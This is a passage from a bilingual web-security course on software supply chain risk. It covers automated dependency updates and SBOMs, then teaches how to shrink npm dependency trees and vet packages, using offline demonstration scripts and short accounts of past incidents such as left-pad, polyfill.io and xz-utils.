<div class="kv"><span class="k">Dependabot (Bot cập nhật sẵn trên GitHub)</span><span class="v">Công cụ tích hợp của GitHub cung cấp cảnh báo bảo mật, tự mở PR vá CVE và cập nhật phiên bản định kỳ qua <code>.github/dependabot.yml</code>.</span></div>
<div class="kv"><span class="k">Renovate (Bot cập nhật đa nền tảng)</span><span class="v">Công cụ mã nguồn mở chạy trên GitHub/GitLab/Bitbucket với bộ luật gom nhóm mạnh, <code>minimumReleaseAge</code> và bảng điều khiển Dependency Dashboard.</span></div>
<div class="kv"><span class="k">Cooldown / minimumReleaseAge (Thời gian chờ làm nguội)</span><span class="v">Khoảng thời gian trì hoãn (3–14 ngày) trước khi đề xuất hoặc tự gộp bản cập nhật thường để tránh cài nhầm gói mới bị chiếm quyền.</span></div>
<div class="kv"><span class="k">Commit SHA pinning (Ghim mã băm commit)</span><span class="v">Trỏ GitHub Action tới đúng mã băm 40 ký tự bất biến của commit thay vì dùng Git tag dễ bị dời đích như <code>@v4</code>.</span></div>
<div class="kv"><span class="k">SBOM (Bảng kê thành phần phần mềm)</span><span class="v">Tệp chuẩn máy đọc được (CycloneDX hoặc SPDX) liệt kê mọi thư viện trực tiếp lẫn bắc cầu, phiên bản, giấy phép và mã băm trong bản build.</span></div>
<div class="kv"><span class="k">PURL (Địa chỉ định danh gói thống nhất)</span><span class="v">Cú pháp chuẩn ECMA-427 (<code>pkg:&lt;type&gt;/&lt;namespace&gt;/&lt;name&gt;@&lt;version&gt;</code>) giúp đối chiếu cùng một thành phần xuyên suốt npm, Maven, Docker và OS.</span></div>
<div class="kv"><span class="k">VEX (Tuyên bố khả năng khai thác lỗ hổng)</span><span class="v">Tuyên bố đi kèm SBOM cho biết một thành phần có lỗ hổng có thật sự khai thác được không (OpenVEX: <code>affected</code>, <code>not_affected</code>, <code>fixed</code>, <code>under_investigation</code>; CycloneDX dùng từ khác như <code>exploitable</code>, <code>in_triage</code>, <code>resolved</code>).</span></div>
</div>

<h3>📌 Tóm tắt</h3>
<ul>
<li>Cập nhật thư viện bằng tay luôn thất bại khi dự án lớn dần (bài học Equifax 2017 và Log4Shell 2021); hãy tự động hoá bằng <strong>Dependabot</strong> hoặc <strong>Renovate</strong> như lớp phòng thủ chủ lực cho <strong>A03:2025 Software Supply Chain Failures</strong>.</li>
<li>Luôn kết hợp <strong>gom nhóm PR</strong> (chống ngộp PR) với <strong>cooldown / <code>minimumReleaseAge</code></strong> (3–14 ngày) để giảm nguy cơ dính gói mới bị chiếm quyền (bản vá bảo mật đã xác nhận vẫn bỏ qua cooldown); với gói bắc cầu và lệnh cài tay, thêm <code>min-release-age</code> của npm, đọc diff lockfile và dùng <code>npm ci</code>.</li>
<li>Tuyệt đối không gọi GitHub Actions bên thứ ba bằng tag khả biến như <code>@v4</code> hay <code>@v45</code> (<code>CVE-2025-30066</code>, vụ <code>tj-actions/changed-files</code> tháng 3/2025): ghim đủ mã commit SHA 40 ký tự, siết quyền <code>GITHUB_TOKEN</code> và để Dependabot/Renovate đề xuất SHA mới cho bạn review; nhớ rằng action ghim SHA không có Dependabot alerts.</li>
<li>Sinh <strong>SBOM</strong> chuẩn (<strong>CycloneDX</strong> hoặc <strong>SPDX</strong> với mã <strong>PURL</strong>) tự động trong CI cho từng bản phát hành — dùng <code>npm sbom --package-lock-only --omit=dev</code> bên Node.js, plugin CycloneDX tích hợp sẵn của Spring Boot 3.3+ bên Java, và <code>syft</code>/<code>trivy</code> cho ảnh Docker.</li>
<li>Lưu kho SBOM nội bộ (tuyệt đối không mở công khai <code>/actuator/sbom</code> hay đặt <code>sbom.json</code> ra web) và kết hợp với <strong>VEX</strong> để ứng phó 0-day phân biệt chính xác dịch vụ <code>affected</code> với báo động giả không chạm tới mã lỗi chỉ trong vài mili-giây.</li>
</ul>

<a class="link-card" href="https://docs.github.com/en/code-security/reference/supply-chain-security/dependabot-options-reference" target="_blank" rel="noopener">
  <span class="lc-ico">🤖</span>
  <span class="lc-body"><span class="lc-title">Tài liệu GitHub — Tham chiếu cấu hình Dependabot</span><span class="lc-sub">Hướng dẫn chính thức cho .github/dependabot.yml gồm groups, cooldown, lịch chạy và cập nhật github-actions.</span></span>
</a>
<a class="link-card" href="https://docs.renovatebot.com/configuration-options/" target="_blank" rel="noopener">
  <span class="lc-ico">🔧</span>
  <span class="lc-body"><span class="lc-title">Tài liệu Renovate — Các tuỳ chọn cấu hình</span><span class="lc-sub">Tài liệu chính thức về minimumReleaseAge, packageRules, auto-merge an toàn và ghim digest cho GitHub Actions.</span></span>
</a>
<a class="link-card" href="https://github.com/advisories/GHSA-mrrh-fwg8-r2c3" target="_blank" rel="noopener">
  <span class="lc-ico">🚨</span>
  <span class="lc-body"><span class="lc-title">Cảnh báo bảo mật GitHub: tj-actions/changed-files (GHSA-mrrh-fwg8-r2c3 / CVE-2025-30066)</span><span class="lc-sub">Hồ sơ chính thức vụ dời tag tháng 3/2025: action được hơn 23.000 kho sử dụng; chỉ lượt chạy trong thời gian bị tấn công mới chạy mã độc, và chỉ một phần lộ bí mật.</span></span>
</a>
<a class="link-card" href="https://cyclonedx.org/" target="_blank" rel="noopener">
  <span class="lc-ico">📦</span>
  <span class="lc-body"><span class="lc-title">Đặc tả OWASP CycloneDX (ECMA-424)</span><span class="lc-sub">Chuẩn SBOM thiên về bảo mật ứng dụng với đồ thị phụ thuộc, PURL và hỗ trợ gốc VEX.</span></span>
</a>
<a class="link-card" href="https://docs.npmjs.com/cli/npm-sbom/" target="_blank" rel="noopener">
  <span class="lc-ico">📋</span>
  <span class="lc-body"><span class="lc-title">Tài liệu npm — Lệnh npm sbom CLI</span><span class="lc-sub">Hướng dẫn chính thức sinh SBOM chuẩn CycloneDX và SPDX trực tiếp từ package-lock.json với --omit=dev.</span></span>
</a>
<a class="link-card" href="https://cheatsheetseries.owasp.org/cheatsheets/Vulnerable_Dependency_Management_Cheat_Sheet.html" target="_blank" rel="noopener">
  <span class="lc-ico">📜</span>
  <span class="lc-body"><span class="lc-title">OWASP Vulnerable Dependency Management Cheat Sheet</span><span class="lc-sub">Checklist chính thức của OWASP về tự động cập nhật, kiểm kê SBOM và quản trị chuỗi cung ứng phần mềm.</span></span>
</a>
</div>
`,
    },
    {
      title: "8.4 — Fewer dependencies, fewer problems|||8.4 — Ít phụ thuộc, ít rắc rối",
      slug: "sec-8-4-it-phu-thuoc",
      type: "LESSON",
      isFreePreview: true,
      description: "Đánh giá gói thư viện theo 7 tiêu chí bảo mật trước khi cài, biết khi nào nên dùng API có sẵn hoặc tự viết thay vì kéo thêm phụ thuộc, và khi nào tuyệt đối phải dùng thư viện chuẩn ngành.",
      content: `
<div class="ml-en">
<span class="eyebrow">Chapter 8 · Lesson 8.4 · Supply chain &amp; dependencies</span>
<h2>Every npm install is a long-term contract you sign with strangers</h2>
<p class="lead">Across <a href="/courses/web-security/learn?lessonSlug=sec-8-1-npm-audit">Lesson 8.1</a>, <a href="/courses/web-security/learn?lessonSlug=sec-8-2-goi-doc">Lesson 8.2</a>, and <a href="/courses/web-security/learn?lessonSlug=sec-8-3-dependabot">Lesson 8.3</a>, you learned how to read <code>npm audit</code> advisories, block malicious <code>postinstall</code> scripts, and automate dependency updates with Dependabot, Renovate, and SBOMs. This lesson focuses on the strongest upstream defence against <strong>A03:2025 Software Supply Chain Failures</strong> (expanded from A06:2021 Vulnerable and Outdated Components): <strong>shrinking your attack surface before a package ever enters <code>package.json</code></strong>. By the end of this lesson, you will measure transitive dependency bloat locally, run a script that automates the measurable part of package vetting, replace an abandoned micro-package that causes an Open Redirect bug on <code>127.0.0.1</code> with Node.js built-in <code>new URL()</code>, draw the exact line between what to write yourself and what you must never hand-roll, and apply the same discipline to Spring Boot.</p>

<h3>1. Why "just one tiny package" turns into a mountain of security debt</h3>
<p>Think of every entry you add to <code>package.json</code> like <strong>cutting a spare house key and handing it to a contractor — who then subcontracts twenty helpers you have never met</strong>. You believe you only hired one person to replace a light bulb, yet twenty strangers now hold access to the same room. In Node.js, third-party packages run inside the exact same process as your Express server: by default there is no sandbox separating a tiny helper library from <code>process.env</code>, your database connection, or your filesystem.</p>
<p>This happens constantly in university team projects (such as SWP391), during OJT internships, and on personal web apps. At midnight before a sprint demo, you need a UUID, a formatted Vietnamese date, an HTTP call, or a padding helper. You copy the first <code>npm install</code> command from an old blog post or an AI chat without checking whether Node.js 22+ already ships that exact feature natively — or how many nested libraries ride along inside <code>node_modules</code>.</p>
<p><strong>What if you install a 20-line helper package today and forget about it?</strong> Even if its code is spotless right now, two things quietly accumulate: first, every transitive dependency (a dependency of a dependency) pulls in its own maintainer accounts, GitHub repositories, and future CVEs; second, two years from now the original author may burn out and hand publishing rights to someone else. Every extra dependency is an ongoing maintenance and trust contract, not a one-time free download.</p>

<div class="lz-stack">
<div class="lz-layer"><span class="lz-k">Layer 1 · package.json</span><span class="lz-v">The 1 line you see and review: a <strong>direct dependency</strong> added by <code>npm install</code>.</span></div>
<div class="lz-layer"><span class="lz-k">Layer 2 · node_modules</span><span class="lz-v"><strong>Transitive dependencies</strong> pulled automatically at depths 2, 3, and 4 — often many times larger than your own code.</span></div>
<div class="lz-layer"><span class="lz-k">Layer 3 · People &amp; CI</span><span class="lz-v">Every maintainer account, npm token, domain name, and build pipeline across that entire tree is part of your trust boundary.</span></div>
<div class="lz-layer"><span class="lz-k">Layer 4 · Runtime power</span><span class="lz-v">Once loaded into your Node.js process (or executed at install time), code in any layer shares access to <code>process.env</code>, network sockets, and disk.</span></div>
</div>

<div class="note-ct"><strong>Lesson from real student production incidents:</strong> In a real student project running in production, maintaining duplicate logic in two places caused an actual security and validation mismatch (one password rule checked 8 characters in the client while the server required 12, and two separate presigned-upload flows bypassed the shared <code>assertSafeUploadType</code> check). Installing multiple overlapping libraries for the same job — for instance keeping <code>axios</code>, <code>node-fetch</code>, and native <code>fetch</code> in the same backend — creates the exact same failure mode: timeouts, SSRF guards, and auth headers get configured on one path and forgotten on another. Fewer moving parts means fewer blind spots.</div>

<p>Let us measure this iceberg directly. The script below runs completely offline on a local sample dependency graph and compares two approaches to the same four everyday tasks (HTTP request, date formatting, UUID generation, and parity check): installing four casual micro-packages versus using built-in Node.js APIs. Quick syntax note: <code>new Set(...)</code> stores unique items without duplicates, and <code>collectTransitive</code> uses a stack (depth-first traversal) to walk every child dependency in the graph.</p>

<pre><code class="language-javascript"><span class="tok-comment">// chay/sec-8-4-it-phu-thuoc/01-dependency-tree-explosion.mjs</span>
<span class="tok-comment">// Compare attack surface: 4 casual helper packages vs built-in Node.js APIs.</span>
import crypto from 'node:crypto';

<span class="tok-comment">// Simulated local registry graph (offline sample data, no network calls)</span>
const registryGraph = {
  'http-client-pro': {
    maintainer: 'dev-alpha',
    license: 'MIT',
    hasInstallScript: false,
    deps: ['mini-agent', 'header-tools', 'retry-box'],
  },
  'mini-agent': {
    maintainer: 'net-utils',
    license: 'MIT',
    hasInstallScript: false,
    deps: ['tls-helper', 'dns-cache-lite'],
  },
  'header-tools': {
    maintainer: 'web-bits',
    license: 'ISC',
    hasInstallScript: false,
    deps: ['case-norm'],
  },
  'retry-box': {
    maintainer: 'async-fan',
    license: 'MIT',
    hasInstallScript: false,
    deps: ['backoff-calc'],
  },
  'tls-helper': {
    maintainer: 'cert-solo',
    license: 'Apache-2.0',
    hasInstallScript: true, <span class="tok-comment">// Hidden postinstall risk buried at depth 3</span>
    deps: [],
  },
  'dns-cache-lite': {
    maintainer: 'cache-ops',
    license: 'MIT',
    hasInstallScript: false,
    deps: ['lru-tiny'],
  },
  'lru-tiny': {
    maintainer: 'solo-2019',
    license: 'MIT',
    hasInstallScript: false,
    deps: [],
  },
  'case-norm': {
    maintainer: 'str-hobby',
    license: 'MIT',
    hasInstallScript: false,
    deps: [],
  },
  'backoff-calc': {
    maintainer: 'math-bits',
    license: 'MIT',
    hasInstallScript: false,
    deps: [],
  },
  'pretty-date-mini': {
    maintainer: 'date-maker',
    license: 'GPL-3.0', <span class="tok-comment">// Copyleft licence risk for proprietary apps</span>
    hasInstallScript: false,
    deps: ['tz-table-pack', 'pad-two'],
  },
  'tz-table-pack': {
    maintainer: 'tz-hobby',
    license: 'MIT',
    hasInstallScript: false,
    deps: [],
  },
  'pad-two': {
    maintainer: 'micro-author',
    license: 'MIT',
    hasInstallScript: false,
    deps: [],
  },
  'quick-uuid-v4': {
    maintainer: 'id-gen',
    license: 'MIT',
    hasInstallScript: false,
    deps: ['rand-bytes-shim'],
  },
  'rand-bytes-shim': {
    maintainer: 'legacy-shim',
    license: 'MIT',
    hasInstallScript: false,
    deps: [],
  },
  'is-even-ish': {
    maintainer: 'tiny-pkg-co',
    license: 'MIT',
    hasInstallScript: false,
    deps: ['is-odd-ish'],
  },
  'is-odd-ish': {
    maintainer: 'tiny-pkg-co',
    license: 'MIT',
    hasInstallScript: false,
    deps: ['is-number-ish'],
  },
  'is-number-ish': {
    maintainer: 'num-check',
    license: 'MIT',
    hasInstallScript: false,
    deps: [],
  },
};

function collectTransitive(directDeps) {
  const visited = new Set();
  const stack = [...directDeps];
  while (stack.length &gt; 0) {
    const pkg = stack.pop();
    if (visited.has(pkg) || !registryGraph[pkg]) continue;
    visited.add(pkg);
    for (const child of registryGraph[pkg].deps) {
      stack.push(child);
    }
  }
  return [...visited];
}

const directDeps = ['http-client-pro', 'pretty-date-mini', 'quick-uuid-v4', 'is-even-ish'];
const allInstalled = collectTransitive(directDeps);
const maintainers = new Set(allInstalled.map((p) =&gt; registryGraph[p].maintainer));
const installScripts = allInstalled.filter((p) =&gt; registryGraph[p].hasInstallScript);
const copyleftLicenses = allInstalled.filter((p) =&gt; registryGraph[p].license.startsWith('GPL'));

console.log('=== PHUONG AN A: Cai 4 goi nho theo thoi quen ===');
console.log('Direct dependencies in package.json:', directDeps.length);
console.log('Total packages installed (with transitive):', allInstalled.length);
console.log('Distinct maintainers you must trust:', maintainers.size);
console.log('Hidden install scripts:', installScripts.join(', ') || 'none');
console.log('Copyleft (GPL) licenses found:', copyleftLicenses.join(', ') || 'none');

console.log('&#92;n=== PHUONG AN B: Dung API tich hop san cua Node.js ===');
const uuid = crypto.randomUUID();
const formattedDate = new Intl.DateTimeFormat('vi-VN', {
  dateStyle: 'short',
  timeStyle: 'medium',
  timeZone: 'Asia/Ho_Chi_Minh',
}).format(new Date('2026-12-01T06:30:00Z'));
const paddedId = String(42).padStart(6, '0');
const isEven = (n) =&gt; Number.isInteger(n) &amp;&amp; n % 2 === 0;

console.log('Direct dependencies:', 0, '| Total packages:', 0, '| Maintainers:', 0);
console.log('crypto.randomUUID() length:', uuid.length, '| format v4 valid:', /^[0-9a-f-]{36}$/.test(uuid));
console.log('Intl.DateTimeFormat:', formattedDate);
console.log('String.padStart(6, "0"):', paddedId);
console.log('isEven(42):', isEven(42), '| isEven(7):', isEven(7));</code></pre>
<div class="out">=== PHUONG AN A: Cai 4 goi nho theo thoi quen ===
Direct dependencies in package.json: 4
Total packages installed (with transitive): 17
Distinct maintainers you must trust: 16
Hidden install scripts: tls-helper
Copyleft (GPL) licenses found: pretty-date-mini

=== PHUONG AN B: Dung API tich hop san cua Node.js ===
Direct dependencies: 0 | Total packages: 0 | Maintainers: 0
crypto.randomUUID() length: 36 | format v4 valid: true
Intl.DateTimeFormat: 13:30:00 1/12/26
String.padStart(6, "0"): 000042
isEven(42): true | isEven(7): false</div>

<p>Read those numbers side by side. Four innocent-looking lines in <code>package.json</code> quietly expanded into <strong>17 installed packages</strong> across <strong>16 distinct maintainers</strong>, smuggled in one hidden install script at depth 3 (<code>tls-helper</code>), and introduced a <code>GPL-3.0</code> licence obligation. Option B accomplished the exact same work with <strong>zero external packages</strong> and zero strangers inside your trust boundary.</p>

<h3>2. The attacker's angle: four real incidents where small or forgotten dependencies broke big systems</h3>
<p>Attackers rarely try to sneak a backdoor directly into Express, PostgreSQL, or the Linux kernel core where hundreds of eyes review every line. Instead, they hunt for the weakest link: a small utility library, an abandoned domain, or a burned-out solo maintainer buried deep inside everyone else's build tree. Four documented incidents illustrate every angle of this risk:</p>
<ul>
<li><strong><code>left-pad</code> (March 2016, npm) — 11 lines of code broke thousands of builds worldwide.</strong> After a trademark dispute over the package name <code>kik</code>, the author unpublished all of his packages from npm, including the tiny 11-line utility <code>left-pad</code> (which simply padded characters onto the start of a string). Because major ecosystems such as Babel and React depended on it transitively, CI pipelines across the industry failed simultaneously. npm had to restore the package and change its unpublish policy to protect dependent projects. Lesson: even without any malware, depending on a micro-package creates a severe <strong>availability</strong> risk — and today JavaScript has built-in <code>String.prototype.padStart()</code>.</li>
<li><strong><code>colors</code> and <code>faker</code> (January 2022, npm) — "protestware" from the legitimate author.</strong> No external hacker broke in at all. The original maintainer of two massively popular libraries intentionally published sabotaged versions (<code>colors@1.4.1</code>, <code>1.4.2</code>, <code>1.4.44-liberty-2</code> and <code>faker@6.6.6</code>) in protest against large companies using open-source software for free. The two did different things: the sabotaged <code>colors</code> releases added an <strong>infinite loop</strong> that printed gibberish and hung any app that loaded them, while <code>faker@6.6.6</code> was a release in which the author had <strong>emptied the library’s own code</strong>. Neither deleted the source code of the projects that installed them. Projects using loose version ranges (<code>^</code>) broke overnight. Lesson: you depend not only on a maintainer's security hygiene, but also on their continued goodwill.</li>
<li><strong><code>polyfill.io</code> (June 2024, Sansec / Cloudflare / Google) — domain takeover of a forgotten browser shim.</strong> For years, websites embedded a single script tag from <code>cdn.polyfill.io</code> to add modern JavaScript features for ancient browsers. After the domain was sold to a new operator (Funnull), the served JavaScript was modified to inject malicious redirects on hundreds of thousands of websites — even though modern browsers no longer needed most of those polyfills at all. Cloudflare and Fastly stood up clean mirrors and Google warned site owners to remove the script. Lesson: external runtime dependencies you never audit or prune become silent takeover targets whenever ownership changes (just like the <code>event-stream</code> handover in 2018 you studied in <a href="/courses/web-security/learn?lessonSlug=sec-8-2-goi-doc">Lesson 8.2</a>).</li>
<li><strong><code>xz-utils</code> (<code>CVE-2024-3094</code>, March 2024, CVSS 10.0) — the ultimate warning about "bus factor = 1".</strong> Although <code>xz-utils</code> is a C compression library rather than an npm package, its lesson applies to every software ecosystem. An anonymous contributor spent more than two years patiently submitting patches and applying social pressure to an exhausted solo maintainer until gaining co-maintainer rights, then slipped a sophisticated backdoor into release tarballs <code>5.6.0</code> and <code>5.6.1</code> targeting OpenSSH on Linux. Lesson: a critical library maintained by a single overwhelmed person is a high-value target for patient adversaries.</li>
</ul>

<h3>3. Seven criteria to vet any package BEFORE running npm install</h3>
<p>Before you add a new package to a personal web app, a university capstone, or a company repository during OJT, spend three minutes running through this 7-point vetting checklist:</p>
<ol>
<li><strong>Necessity (Does the platform already do this?):</strong> Check whether Node.js 20/22+, standard JavaScript, or a library already in your <code>package.json</code> solves the problem cleanly.</li>
<li><strong>Dependency footprint (How wide is the tree?):</strong> Inspect how many direct and transitive packages it pulls in. A zero-dependency utility is dramatically easier to audit than a helper that drags in 40 packages.</li>
<li><strong>Maintenance &amp; bus factor (Who is home?):</strong> Look at the repository's commit activity, release cadence, issue responses, and number of active maintainers. Beware both extremes: a package untouched for five years with unfixed issues <em>and</em> a brand-new package published yesterday with no track record.</li>
<li><strong>Lifecycle scripts &amp; provenance (Does it run code on install, and where was it built?):</strong> Check whether it declares <code>preinstall</code>/<code>install</code>/<code>postinstall</code> scripts (recall <a href="/courses/web-security/learn?lessonSlug=sec-8-2-goi-doc">Lesson 8.2</a>) and whether releases carry an <strong>npm provenance</strong> attestation linking the published tarball cryptographically back to its public CI build (GitHub Actions / GitLab CI via Sigstore). <strong>Know the limit:</strong> provenance only proves which commit and CI run built the package; it does not prove that code is clean. A malicious author, or an attacker who has taken over the CI pipeline, can still produce perfectly valid provenance, so a badge never replaces the other checks.</li>
<li><strong>Vulnerability track record:</strong> Search the package on GitHub Advisory Database or OSV. Having past CVEs is not automatically bad — every large project has bugs — what matters is whether maintainers patch promptly and publish clear advisories.</li>
<li><strong>Reputation &amp; name verification:</strong> Confirm exact spelling (guarding against typosquatting and AI slopsquatting), check that the npm page links to the genuine GitHub organisation, and verify download volume makes sense for the library's age.</li>
<li><strong>Licence compatibility:</strong> Confirm the licence fits your project. Permissive licences (<code>MIT</code>, <code>Apache-2.0</code>, <code>BSD-2-Clause</code>, <code>BSD-3-Clause</code>, <code>ISC</code>) are generally safe for commercial and closed-source products; strong copyleft licences (<code>GPL</code>, <code>AGPL</code>) can legally require you to open-source your own application if bundled improperly — an instant blocker in corporate OJT reviews.</li>
</ol>

<div class="lz-flow">
<div class="lz-step"><span class="lz-k">Step 1</span><span class="lz-t">Define the exact need</span><span class="lz-d">Write down the 1–2 functions you actually need (for example, parse a URL or generate a UUID), not a vague wish list.</span></div>
<div class="lz-step"><span class="lz-k">Step 2</span><span class="lz-t">Check built-ins first</span><span class="lz-d">Search Node.js built-in modules (<code>node:crypto</code>, <code>node:url</code>, <code>node:test</code>, <code>fetch</code>, <code>Intl</code>) and libraries already in <code>package.json</code>.</span></div>
<div class="lz-step"><span class="lz-k">Step 3</span><span class="lz-t">Classify risk domain</span><span class="lz-d">Is it simple glue logic (candidate to write yourself) or hard security/parsing (crypto, HTML sanitization, OAuth — must use a battle-tested library)?</span></div>
<div class="lz-step"><span class="lz-k">Step 4</span><span class="lz-t">Run the 7-point vet</span><span class="lz-d">Inspect transitive count, bus factor, lifecycle scripts, npm provenance, open advisories, exact spelling, and licence.</span></div>
<div class="lz-step"><span class="lz-k">Step 5</span><span class="lz-t">Justify &amp; lock</span><span class="lz-d">State why the package is needed in the PR description, commit <code>package-lock.json</code>, and remove any library it replaces.</span></div>
</div>

<p>In real projects, you can inspect a package before installing it with built-in npm CLI commands (this block queries the live npm registry, so it is shown for reference without captured <code>.out</code> output; the script further below scores offline the part of the checklist that can be measured):</p>

<pre><code class="language-bash"><span class="tok-comment"># Inspect package metadata, direct deps, scripts, licence, and maintainers BEFORE installing</span>
npm view &lt;package-name&gt; version license dependencies scripts maintainers time.modified

<span class="tok-comment"># Preview without installing (how much gets listed differs between npm versions)</span>
npm install &lt;package-name&gt; --dry-run --verbose

<span class="tok-comment"># Reliable way to see the whole tree: resolve it in a throwaway folder, run no scripts, read the lockfile</span>
d=&#36;(mktemp -d) &amp;&amp; cd "&#36;d" &amp;&amp; npm init -y
npm install &lt;package-name&gt; --package-lock-only --ignore-scripts
npm ls --all --package-lock-only

<span class="tok-comment"># Verify registry signatures and provenance attestations of currently installed packages</span>
npm audit signatures

<span class="tok-comment"># Find packages listed in package.json that are no longer imported anywhere in your codebase</span>
npx knip</code></pre>

<p>Run the local evaluator below. It automates <strong>only the measurable part</strong> of the checklist, as 8 rules: unpatched High/Critical advisories, lifecycle scripts, licence, transitive count, release age, maintainer count, provenance and weekly downloads. It does <strong>not</strong> check necessity, or the exact name and repository reputation: you must do those two by hand. For vulnerability history it only looks at advisories that are still unpatched, not at how fast past ones were fixed. So <code>no automated flags</code> means “nothing the script can see”, not “safe”. <strong>Note:</strong> the three objects in <code>candidatePackages</code> are local sample snapshots modelled after metadata you gather from <code>npm view</code> and advisory databases, so the demo runs offline and reproducibly.</p>

<pre><code class="language-javascript"><span class="tok-comment">// chay/sec-8-4-it-phu-thuoc/02-vet-package-score.mjs</span>
<span class="tok-comment">// Automates the MEASURABLE part of package vetting (8 rules, runs locally).</span>
<span class="tok-comment">// Necessity and exact name / repository reputation still need a manual check.</span>

const ALLOWED_LICENSES = new Set(['MIT', 'Apache-2.0', 'BSD-2-Clause', 'BSD-3-Clause', 'ISC']);

<span class="tok-comment">// Sample offline snapshots modelled after npm view / advisory metadata (no network calls)</span>
const candidatePackages = [
  {
    name: 'zod-like-validator',
    transitiveDeps: 0,
    monthsSinceLastRelease: 2,
    maintainersCount: 4,
    hasLifecycleScripts: false,
    hasProvenance: true,
    unpatchedHighOrCritical: 0,
    weeklyDownloads: 4200000,
    license: 'MIT',
  },
  {
    name: 'legacy-slug-helper',
    transitiveDeps: 18,
    monthsSinceLastRelease: 54,
    maintainersCount: 1,
    hasLifecycleScripts: false,
    hasProvenance: false,
    unpatchedHighOrCritical: 0,
    weeklyDownloads: 15000,
    license: 'MIT',
  },
  {
    name: 'fast-env-boost',
    transitiveDeps: 29,
    monthsSinceLastRelease: 0,
    maintainersCount: 1,
    hasLifecycleScripts: true,
    hasProvenance: false,
    unpatchedHighOrCritical: 1,
    weeklyDownloads: 38,
    license: 'AGPL-3.0',
  },
];

function evaluatePackage(pkg) {
  let score = 100;
  const flags = [];

  if (pkg.unpatchedHighOrCritical &gt; 0) {
    score -= 40;
    flags.push('CRITICAL: has unpatched High/Critical advisory');
  }
  if (pkg.hasLifecycleScripts) {
    score -= 25;
    flags.push('HIGH: declares preinstall/postinstall script');
  }
  if (!ALLOWED_LICENSES.has(pkg.license)) {
    score -= 20;
    flags.push('LEGAL: license ' + pkg.license + ' not on allowlist');
  }
  if (pkg.transitiveDeps &gt; 15) {
    score -= 15;
    flags.push('BLOAT: ' + pkg.transitiveDeps + ' transitive dependencies');
  }
  if (pkg.monthsSinceLastRelease &gt; 24) {
    score -= 15;
    flags.push('STALE: last release was ' + pkg.monthsSinceLastRelease + ' months ago');
  }
  if (pkg.maintainersCount &lt;= 1) {
    score -= 10;
    flags.push('BUS_FACTOR: single maintainer');
  }
  if (!pkg.hasProvenance) {
    score -= 5;
    flags.push('SUPPLY_CHAIN: no npm provenance signature');
  }
  if (pkg.weeklyDownloads &lt; 500) {
    score -= 10;
    flags.push('LOW_ADOPTION: only ' + pkg.weeklyDownloads + ' weekly downloads');
  }

  score = Math.max(0, score);
  const verdict =
    pkg.unpatchedHighOrCritical &gt; 0 || score &lt; 50
      ? 'REJECT'
      : score &lt; 80
        ? 'REVIEW_CAREFULLY'
        : 'APPROVE';

  return { name: pkg.name, score, verdict, flags };
}

for (const pkg of candidatePackages) {
  const result = evaluatePackage(pkg);
  console.log('Package: ' + result.name);
  console.log('  Score: ' + result.score + '/100 -&gt; Verdict: ' + result.verdict);
  if (result.flags.length === 0) {
    console.log('  Flags: no automated flags');
  } else {
    for (const flag of result.flags) {
      console.log('  - ' + flag);
    }
  }
}</code></pre>
<div class="out">Package: zod-like-validator
  Score: 100/100 -&gt; Verdict: APPROVE
  Flags: no automated flags
Package: legacy-slug-helper
  Score: 55/100 -&gt; Verdict: REVIEW_CAREFULLY
  - BLOAT: 18 transitive dependencies
  - STALE: last release was 54 months ago
  - BUS_FACTOR: single maintainer
  - SUPPLY_CHAIN: no npm provenance signature
Package: fast-env-boost
  Score: 0/100 -&gt; Verdict: REJECT
  - CRITICAL: has unpatched High/Critical advisory
  - HIGH: declares preinstall/postinstall script
  - LEGAL: license AGPL-3.0 not on allowlist
  - BLOAT: 29 transitive dependencies
  - BUS_FACTOR: single maintainer
  - SUPPLY_CHAIN: no npm provenance signature
  - LOW_ADOPTION: only 38 weekly downloads</div>

<p>Notice how <code>legacy-slug-helper</code> has <strong>zero known CVEs</strong> yet still lands in <code>REVIEW_CAREFULLY</code> (55/100). That is a vital shift in mindset: <code>npm audit</code> reporting "0 vulnerabilities" only tells you nobody has published an advisory yet — it does not tell you the package was abandoned 4.5 years ago with 18 transitive dependencies and a single maintainer.</p>

<div class="pitfall co-tieu-de"><p><strong>Trap — assuming moving a package to <code>devDependencies</code> or deleting its <code>import</code> removes the risk.</strong> First, packages in <code>devDependencies</code> still run on your laptop and on your CI build server — the exact machines that hold <code>.env</code> files, SSH keys, and deployment tokens. Second, deleting <code>import foo from 'foo'</code> while leaving <code>foo</code> inside <code>package.json</code> leaves it installed in <code>node_modules</code> and <code>package-lock.json</code>, where lifecycle scripts and audit alerts keep firing. Always remove unused packages with <code>npm uninstall &lt;pkg&gt;</code> and commit the updated lockfile.</p></div>

<h3>4. When to write it yourself — and when you MUST NOT roll your own</h3>
<p>"Fewer dependencies" is <strong>not</strong> an excuse to write everything from scratch. Hand-rolling a broken password hasher, JWT verifier, or regex HTML filter is far more dangerous than installing a well-maintained, industry-standard library. The real engineering skill is telling the three zones apart:</p>

<div class="lz-map">
<div class="lz-node"><span class="lz-badge">1</span><div class="lz-nbody"><div class="lz-ntitle">Green Zone — Use built-in Node.js / Web Standard APIs (0 extra deps)</div><div class="lz-nsub"><code>fetch</code> + <code>AbortSignal.timeout()</code>, <code>new URL()</code>, <code>crypto.randomUUID()</code>, <code>crypto.timingSafeEqual()</code>, <code>crypto.scryptSync()</code>, <code>structuredClone()</code>, <code>Intl.DateTimeFormat</code>, <code>fs.rmSync</code>, <code>util.parseArgs()</code>, <code>node:test</code>.</div></div></div>
<div class="lz-node"><span class="lz-badge">2</span><div class="lz-nbody"><div class="lz-ntitle">Yellow Zone — Write 5–30 clear lines yourself (+ unit tests)</div><div class="lz-nsub">Small domain helpers with simple, fully testable edge cases: a <code>pick(obj, allowedFields)</code> allowlist against Mass Assignment (<a href="/courses/web-security/learn?lessonSlug=sec-3-3-mass-assignment">Lesson 3.3</a>), same-origin redirect validation using <code>new URL()</code> (short, but with real traps: see section 5), Vietnamese currency formatting, or simple string padding/slug rules.</div></div></div>
